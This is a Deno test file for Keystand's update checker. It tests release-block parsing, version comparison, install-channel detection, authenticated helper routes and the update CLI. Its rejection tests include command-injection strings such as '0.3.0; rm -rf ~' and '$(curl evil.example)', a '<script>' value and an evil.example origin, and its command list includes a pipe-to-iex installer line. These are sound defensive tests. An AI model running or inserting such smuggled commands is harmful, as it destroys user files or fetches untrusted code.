// The update indicator: the signed feed's optional `release` block (src/core/update.ts parseRelease, the bundler,
// older verifiers ignoring it), version comparison, install-channel detection and the fixed commands, the report, the
// helper's /version (CLI) and /ext/version (paired extension) behind their auth, `keystand update`, and
// `deno task release latest`. Temp HOMEs and test keys only; nothing talks to 8798.
import { assert, assertEquals, assertRejects } from "./_assert.ts";
import { allowTestRoots, deadPort, ROOT, tempHome } from "./_helpers.ts";
import {
  cmpVersion,
  installChannel,
  isNewer,
  parseRelease,
  releaseFrom,
  RESTART_NOTE,
  UPDATE_COMMANDS,
  versionReport,
} from "../../src/core/update.ts";
import { verifyBundle } from "../../src/core/feed.ts";
import { recipeCandidates } from "../../src/core/resolve.ts";
import * as pub from "../../tools/feed_publish.ts";
import { startHelper } from "../../src/helper/server.ts";
import { VERSION } from "../../src/generated/build_info.ts";
import { cmdUpdate, doctorUpdateLine } from "../../src/cli/update.ts";
import { writeLatest } from "../../tools/release.ts";

allowTestRoots();
const enc = new TextEncoder();

// ------------------------------------------------------------------ parseRelease

Deno.test("release block: valid, absent, malformed and hostile values (fail closed: the whole block)", () => {
  assertEquals(parseRelease({ cli: "0.3.0", extension: "1.0.1" }), { cli: "0.3.0", extension: "1.0.1" });
  assertEquals(parseRelease({ cli: "0.3.0" }), { cli: "0.3.0" });
  assertEquals(parseRelease({ extension: "1.2" }), { extension: "1.2" }, "Chrome versions: 1-4 numbers");
  assertEquals(
    parseRelease({ cli: "1.2.3", extension: "1.0.1", minCli: "1.0.0", minExtension: "1.0.0", notes: "ignored" }),
    { cli: "1.2.3", extension: "1.0.1", minCli: "1.0.0", minExtension: "1.0.0" },
    "unknown fields are dropped, not copied",
  );
  for (
    const bad of [
      undefined,
      null,
      "0.3.0",
      [],
      {},
      { notes: "x" },
      { cli: 3 },
      { cli: "0.3" }, // the CLI is X.Y.Z
      { cli: "v0.3.0" },
      { cli: "0.3.0-beta" }, // prereleases are never announced
      { cli: "0.3.0 " },
      { cli: "0.3.0\n" },
      { cli: "0.3.0; rm -rf ~" },
      { cli: "$(curl evil.example)" },
      { cli: "123456.0.0" },
      { cli: "0.3.0", extension: "1.0.0.0.1" },
      { cli: "0.3.0", extension: "<script>" },
      { cli: "0.3.0", extension: "1.0.1", minCli: "0.4.0" }, // minimum above latest
      { extension: "1.0.1", minCli: "0.1.0" }, // a minimum without its latest
      { cli: "0.3.0", minExtension: "1.0.0" },
      { cli: "0.3.0", extension: "1.0.1", minExtension: "2" },
    ]
  ) assertEquals(parseRelease(bad), null, JSON.stringify(bad));
});

Deno.test("versions: numeric parts, missing parts are 0, a prerelease sorts before its release", () => {
  assertEquals(cmpVersion("0.3.0", "0.2.9"), 1);
  assertEquals(cmpVersion("0.10.0", "0.9.0"), 1, "numbers, not strings");
  assertEquals(cmpVersion("1.0", "1.0.0"), 0);
  assertEquals(cmpVersion("2.0.0-phase4", "2.0.0"), -1);
  assertEquals(cmpVersion("2.0.0", "2.0.0-phase4"), 1);
  assertEquals(cmpVersion("2.0.0-a", "2.0.0-b"), 0);
  assertEquals(cmpVersion("x", "1.0.0"), null);
  assert(isNewer("2.0.0", "2.0.0-phase4"));
  assert(!isNewer("1.0.0", "1.0.0"));
  assert(!isNewer(null, "1.0.0") && !isNewer("1.0.0", null) && !isNewer("1.0.0; x", "0.1.0"));
});

// ------------------------------------------------------------------ channel and command

Deno.test("install channel: from the executable path; one fixed command each", () => {
  assertEquals(installChannel("/opt/homebrew/bin/keystand"), "brew");
  assertEquals(installChannel("/usr/local/bin/keystand", "/usr/local/Cellar/keystand/0.3.0/bin/keystand"), "brew");
  assertEquals(installChannel("/home/linuxbrew/.linuxbrew/bin/keystand-helper"), "brew");
  assertEquals(
    installChannel("/Users/me/.nvm/versions/node/v22/lib/node_modules/@keystand/darwin-arm64/bin/keystand"),
    "npm",
  );
  assertEquals(installChannel("/Users/me/.local/bin/keystand"), "curl");
  assertEquals(installChannel("/usr/local/bin/keystand"), "curl", "KEYSTAND_INSTALL_DIR=/usr/local/bin, no Cellar");
  assertEquals(installChannel("/Users/me/src/keystand/dist/keystand"), "checkout");
  assertEquals(installChannel("/Users/me/.deno/bin/deno"), "source");
  assertEquals(installChannel("C:\\Users\\me\\AppData\\Local\\Keystand\\bin\\keystand.exe"), "powershell");
  assertEquals(installChannel("C:\\Users\\me\\src\\keystand\\dist\\keystand.exe"), "checkout");
  assertEquals(installChannel("C:\\Users\\me\\scoop\\deno.exe"), "source");
  assertEquals(UPDATE_COMMANDS, {
    brew: "brew upgrade keystand",
    npm: "npm install -g keystand",
    curl: "keystand update",
    powershell: "irm https://keystand.dev/install.ps1 | iex",
    checkout: "git pull && deno task compile",
    source: "git pull",
  });
  // the npm package name and the installer line are the ones the packages and the site really use
  const pj = JSON.parse(Deno.readTextFileSync(`${ROOT}/packages/npm/keystand/package.json`));
  assertEquals(UPDATE_COMMANDS.npm, `npm install -g ${pj.name}`);
  assert(Deno.readTextFileSync(`${ROOT}/docs/release.md`).includes(UPDATE_COMMANDS.curl));
  assert(Deno.readTextFileSync(`${ROOT}/docs/windows.md`).includes(UPDATE_COMMANDS.powershell));
  // the extension shows only these (extension/update.js UPDATE_COMMANDS_KNOWN)
  const js = Deno.readTextFileSync(`${ROOT}/extension/update.js`);
  for (const c of Object.values(UPDATE_COMMANDS)) assert(js.includes(JSON.stringify(c)), c);
});

// ------------------------------------------------------------------ the report

Deno.test("report: update available, required, and which side of the pair is too old", () => {
  const rel = { cli: "0.3.0", extension: "1.0.1", minCli: "0.2.5", minExtension: "1.0.0" };
  const base = { engine: 9, release: rel, feedVersion: 202612120000, channel: "brew" as const };
  const r = versionReport({ ...base, cli: "0.2.9", extension: { version: "1.0.0", engine: 9 } });
  assertEquals(r.cli, { current: "0.2.9", latest: "0.3.0", updateAvailable: true, required: false });
  assertEquals(r.extension, { current: "1.0.0", latest: "1.0.1", updateAvailable: true, required: false });
  assertEquals([r.incompatible, r.command, r.restart], [null, "brew upgrade keystand", RESTART_NOTE]);
  assertEquals(versionReport({ ...base, cli: "0.2.0", extension: null }).cli.required, true);
  assertEquals(versionReport({ ...base, cli: "0.2.0", extension: null }).incompatible, "helper-old");
  assertEquals(
    versionReport({ ...base, cli: "0.3.0", extension: { version: "1.0.1", engine: 8 } }).incompatible,
    "extension-old",
  );
  assertEquals(
    versionReport({ ...base, cli: "0.3.0", extension: { version: "0.9.0", engine: 9 } }).incompatible,
    "extension-old",
  );
  // a newer extension engine with an older helper is no reason to update: the helper sends only jobs it knows
  assertEquals(
    versionReport({ ...base, cli: "0.3.0", extension: { version: "1.0.1", engine: 10 } }).incompatible,
    null,
  );
  assertEquals(
    versionReport({ ...base, cli: "0.2.0", extension: { version: "1.0.1", engine: 8 } }).incompatible,
    "both",
  );
  // no release block: nothing is "available", the pair check still works
  const none = versionReport({ ...base, release: null, cli: VERSION, extension: { version: "1.0.0", engine: 9 } });
  assertEquals([none.cli.latest, none.cli.updateAvailable, none.incompatible], [null, false, null]);
  // doctor's one line
  assertEquals(doctorUpdateLine(none), null);
  const [text, next] = doctorUpdateLine(r)!;
  assert(text.includes("0.3.0") && next.startsWith("brew upgrade keystand"));
});

// ------------------------------------------------------------------ the bundle

async function testKey(home: string) {
  await pub.keygen({ keyId: "test-1", privatePath: `${home}/k.private.json`, publicPath: `${home}/k.public.json` });
  return await pub.loadKeyFile(`${home}/k.private.json`);
}
const RECIPE_DIR = async (home: string) => {
  const d = `${home}/repo/recipes`;
  await Deno.mkdir(d, { recursive: true });
  // one shipped recipe from the library is enough
  for await (const e of Deno.readDir(`${ROOT}/recipes`)) {
    if (!e.name.endsWith(".json")) continue;
    const r = JSON.parse(await Deno.readTextFile(`${ROOT}/recipes/${e.name}`));
    if (r?.verified?.level === "minted") {
      await Deno.copyFile(`${ROOT}/recipes/${e.name}`, `${d}/${e.name}`);
      return { dir: d, site: r.site as string };
    }
  }
  throw new Error("no minted recipe");
};

Deno.test("bundle: release/latest.json beside recipes/ becomes the signed `release` block; absent: none; bad: refused", async () => {
  const home = await tempHome();
  allowTestRoots(home);
  const { dir } = await RECIPE_DIR(home);
  const plain = await pub.buildBundle({ recipesDir: dir, version: 202612120000, commit: "t" });
  assertEquals("release" in plain.bundle, false, "no file: no block (and the bytes stay what they were)");
  await Deno.mkdir(`${home}/repo/release`);
  await Deno.writeTextFile(
    `${home}/repo/release/latest.json`,
    JSON.stringify({ extension: "1.0.1", cli: "0.3.0", x: 1 }),
  );
  const built = await pub.buildBundle({ recipesDir: dir, version: 202612120000, commit: "t" });
  assertEquals(built.bundle.release, { cli: "0.3.0", extension: "1.0.1" });
  for (const bad of ['{"cli": "0.3.0-rc1"}', '{"cli": "0.3.0; sh"}', "not json", "{}"]) {
    await Deno.writeTextFile(`${home}/repo/release/latest.json`, bad);
    await assertRejects(() => pub.buildBundle({ recipesDir: dir, version: 202612120000 }), "latest.json is not");
  }
  await assertRejects(() => pub.readRelease(`${home}/repo/release/latest.json`), "not a valid release block");
  assertEquals(await pub.readRelease(`${home}/nope.json`), null);
});

Deno.test("bundle: the verifier and recipe resolution accept a bundle with `release` and ignore it (older helpers)", async () => {
  const home = await tempHome();
  allowTestRoots(home);
  const { dir, site } = await RECIPE_DIR(home);
  await Deno.mkdir(`${home}/repo/release`);
  await Deno.writeTextFile(`${home}/repo/release/latest.json`, JSON.stringify({ cli: "0.3.0", extension: "1.0.1" }));
  const key = await testKey(home);
  const built = await pub.buildBundle({ recipesDir: dir, version: 202612120000, commit: "t" });
  const { sigText, pubs } = await pub.signBundle(built.bytes, [key]);
  const b = await verifyBundle(built.bytes, sigText, pubs); // the same check every released helper runs
  assertEquals(b.release, { cli: "0.3.0", extension: "1.0.1" });
  // a re-signed tamper of the block alone still fails closed at the signature
  const forged = JSON.parse(new TextDecoder().decode(built.bytes));
  forged.release.cli = "9.9.9";
  await assertRejects(() => verifyBundle(enc.encode(JSON.stringify(forged)), sigText, pubs), "no valid signature");
  // resolution off the verified cache: the recipe is served as before
  const feedDir = `${home}/feed`;
  await Deno.mkdir(feedDir);
  await Deno.writeFile(`${feedDir}/recipes.json`, built.bytes);
  await Deno.writeTextFile(`${feedDir}/recipes.json.sig`, sigText);
  const places = { userRecipes: `${home}/u`, devRecipes: null, feedDir, bundled: null };
  const { officialBundles } = await import("../../src/core/resolve.ts");
  const bundles = await officialBundles(places, pubs);
  assertEquals(releaseFrom(bundles), { release: { cli: "0.3.0", extension: "1.0.1" }, version: 202612120000 });
  assertEquals(releaseFrom([["feed", { version: 1, release: { cli: "x" } }]]), null, "an invalid block is no block");
  // TRUSTED_KEYS (the real pin) doesn't know the test key: no official recipes from this cache, no crash
  assertEquals((await recipeCandidates(site, { ...places, warn: () => {} })).length, 0);
  // the extension's verifier (extension/bundled.js) checks only format, version and recipes: the field is ignored
  const bundledJs = await Deno.readTextFile(`${ROOT}/extension/bundled.js`);
  assert(!bundledJs.includes("release"), "bundled.js never reads the block");
});

// ------------------------------------------------------------------ the helper routes

async function boot(trusted?: Record<string, string>, feed?: { bytes: Uint8Array; sig: string }) {
  const home = await Deno.makeTempDir({ prefix: "keystand-deno-update-" });
  allowTestRoots(home);
  const kr = `${home}/.keystand`;
  await Deno.mkdir(`${kr}/feed`, { recursive: true });
  if (feed) {
    await Deno.writeFile(`${kr}/feed/recipes.json`, feed.bytes);
    await Deno.writeTextFile(`${kr}/feed/recipes.json.sig`, feed.sig);
  }
  const h = await startHelper({
    home: kr,
    places: { userRecipes: `${kr}/recipes`, devRecipes: null, feedDir: `${kr}/feed`, bundled: null },
    registry: null,
    repo: null,
    port: 0,
    pollSeconds: 1,
    feedEverySeconds: null,
    log: () => {},
    ...(trusted ? { trusted } : {}),
  } as any);
  const cli = (await Deno.readTextFile(`${kr}/next/cli.token`)).trim();
  const call = async (path: string, headers: Record<string, string> = {}) => {
    const r = await fetch(`http://127.0.0.1:${h.port}${path}`, { headers: { "X-Keystand": "1", ...headers } });
    const t = await r.text();
    return { status: r.status, body: t ? JSON.parse(t) : null };
  };
  return { h, kr, cli, call };
}
const EXT = { Origin: "chrome-extension://fakeextensionid" };

Deno.test("helper: /version is CLI-only, /ext/version pairing-only; /health adds only this helper's version", async () => {
  const home = await tempHome();
  allowTestRoots(home);
  const key = await testKey(home);
  const bundle = {
    format: 1,
    version: 202612120000,
    generatedAt: "2026-12-12T00:00:00Z",
    commit: "t",
    minEngine: 2,
    recipes: {},
    release: { cli: "99.0.0", extension: "99.0.0" },
  };
  const bytes = enc.encode(JSON.stringify(bundle));
  const { sigText, pubs } = await pub.signBundle(bytes, [key]);
  const t = await boot(pubs, { bytes, sig: sigText });
  try {
    const health = await t.call("/health");
    assertEquals([health.status, health.body.version], [200, VERSION]);
    assertEquals(JSON.stringify(health.body).includes("99.0.0"), false, "latest versions are not on /health");
    // no token, a web origin, a made-up token: refused
    assertEquals((await t.call("/version")).status, 401);
    assertEquals((await t.call("/ext/version")).status, 403);
    assertEquals((await t.call("/ext/version", { ...EXT, "X-Keystand-Token": "cd".repeat(32) })).status, 403);
    assertEquals((await t.call("/version", { Origin: "https://evil.example", "X-Keystand-Token": t.cli })).status, 403);
    // the CLI token is not a pairing
    assertEquals((await t.call("/ext/version", { "X-Keystand-Token": t.cli })).status, 403);
    // CLI
    const v = await t.call("/version", { "X-Keystand-Token": t.cli });
    assertEquals(v.status, 200);
    assertEquals(v.body.schema, "keystand.versions/1");
    assertEquals(v.body.cli.latest, "99.0.0");
    assertEquals(v.body.cli.updateAvailable, true);
    assertEquals(v.body.feedVersion, 202612120000);
    assert(Object.values(UPDATE_COMMANDS).includes(v.body.command));
    assertEquals(v.body.extensions, []);
    // pair an extension, then ask as it, with its own version and engine (junk headers become unknown)
    const token = "ab".repeat(32);
    const code = "123456";
    const pr = await fetch(`http://127.0.0.1:${t.h.port}/pair/request`, {
      method: "POST",
      headers: { "X-Keystand": "1", "Content-Type": "application/json", ...EXT },
      body: JSON.stringify({ code, token, profile: "me@example.com", engine: 9, version: "1.0.0" }),
    });
    await pr.body?.cancel();
    const pc = await fetch(`http://127.0.0.1:${t.h.port}/pair/confirm`, {
      method: "POST",
      headers: { "X-Keystand": "1", "Content-Type": "application/json", "X-Keystand-Token": t.cli },
      body: JSON.stringify({ code }),
    });
    assertEquals(pc.status, 200);
    await pc.body?.cancel();
    const e = await t.call("/ext/version", {
      ...EXT,
      "X-Keystand-Token": token,
      "X-Keystand-Version": "1.0.0",
      "X-Keystand-Engine": "8",
    });
    assertEquals(e.status, 200);
    assertEquals(e.body.extension, { current: "1.0.0", latest: "99.0.0", updateAvailable: true, required: false });
    assertEquals(e.body.engine.extension, 8);
    assertEquals(e.body.incompatible, "extension-old");
    const junk = await t.call("/ext/version", {
      ...EXT,
      "X-Keystand-Token": token,
      "X-Keystand-Version": "1.0.0; rm -rf ~",
      "X-Keystand-Engine": "nine",
    });
    assertEquals([junk.body.extension.current, junk.body.engine.extension, junk.body.incompatible], [null, null, null]);
    // the paired extension can't read the CLI's /version (it lists every profile)
    assertEquals((await t.call("/version", { ...EXT, "X-Keystand-Token": token })).status, 401);
  } finally {
    await t.h.stop();
  }
});

Deno.test("helper: no verified feed (or an untrusted one): latest unknown, never an error", async () => {
  const bytes = enc.encode(JSON.stringify({ format: 1, version: 1, recipes: {}, release: { cli: "99.0.0" } }));
  const t = await boot(undefined, { bytes, sig: '{"sigs": []}' });
  try {
    const v = await t.call("/version", { "X-Keystand-Token": t.cli });
    assertEquals([v.status, v.body.cli.latest, v.body.cli.updateAvailable, v.body.feedVersion], [
      200,
      null,
      false,
      null,
    ]);
  } finally {
    await t.h.stop();
  }
});

// ------------------------------------------------------------------ keystand update

Deno.test("keystand update: reports, prints the fixed command or 'latest unknown', exit 0, --json result", async () => {
  const home = await tempHome();
  allowTestRoots(home);
  const prev = Deno.env.get("KEYSTAND_NEXT_PORT");
  Deno.env.set("KEYSTAND_NEXT_PORT", String(deadPort())); // no helper
  try {
    const lines: string[] = [];
    const c = {
      home,
      places: { userRecipes: `${home}/recipes`, devRecipes: null, feedDir: `${home}/feed`, bundled: null },
      repo: null,
      registry: null,
      out: (s = "") => lines.push(s),
      err: (s: string) => lines.push(s),
    };
    assertEquals(await cmdUpdate(c, {}), 0);
    const text = lines.join("\n");
    assert(text.includes(`Couldn't check for a newer Keystand (you have ${VERSION})`), text);
    assert(text.includes("Keystand isn't running"), text);
    lines.length = 0;
    assertEquals(await cmdUpdate(c, { "--json": true }), 0);
    const j = JSON.parse(lines.join("\n"));
    assertEquals([j.schema, j.status, j.action, j.exit], ["keystand.result/1", "ok", "update", 0]);
    assertEquals(j.versions.cli.current, VERSION);
    assert(Object.values(UPDATE_COMMANDS).includes(j.versions.command));
    assertEquals(j.versions.restart, RESTART_NOTE);
    // read-only: the temp home is untouched
    assertEquals([...Deno.readDirSync(home)].length, 0);
  } finally {
    if (prev === undefined) Deno.env.delete("KEYSTAND_NEXT_PORT");
    else Deno.env.set("KEYSTAND_NEXT_PORT", prev);
  }
});

// ------------------------------------------------------------------ deno task release latest

Deno.test("release latest: writes release/latest.json from the given versions; refuses prereleases and bad minimums", async () => {
  const root = (await tempHome()) + "/";
  allowTestRoots(root);
  await Deno.mkdir(`${root}extension`);
  await Deno.writeTextFile(`${root}extension/manifest.json`, JSON.stringify({ version: "1.0.4" }));
  const text = await writeLatest(root, { cli: "0.3.0" });
  assertEquals(JSON.parse(text), { cli: "0.3.0", extension: "1.0.4" });
  assertEquals(await Deno.readTextFile(`${root}release/latest.json`), text);
  assertEquals(
    JSON.parse(await writeLatest(root, { cli: "0.3.0", extension: "1.0.5", minCli: "0.2.0" })),
    { cli: "0.3.0", extension: "1.0.5", minCli: "0.2.0" },
  );
  await assertRejects(() => writeLatest(root, { cli: "0.3.0-rc1" }), "not a valid release block");
  await assertRejects(() => writeLatest(root, { cli: "0.3.0", minCli: "0.4.0" }), "not a valid release block");
  // the file it writes is exactly what the bundler accepts
  assertEquals(await pub.readRelease(`${root}release/latest.json`), {
    cli: "0.3.0",
    extension: "1.0.5",
    minCli: "0.2.0",
  });
});
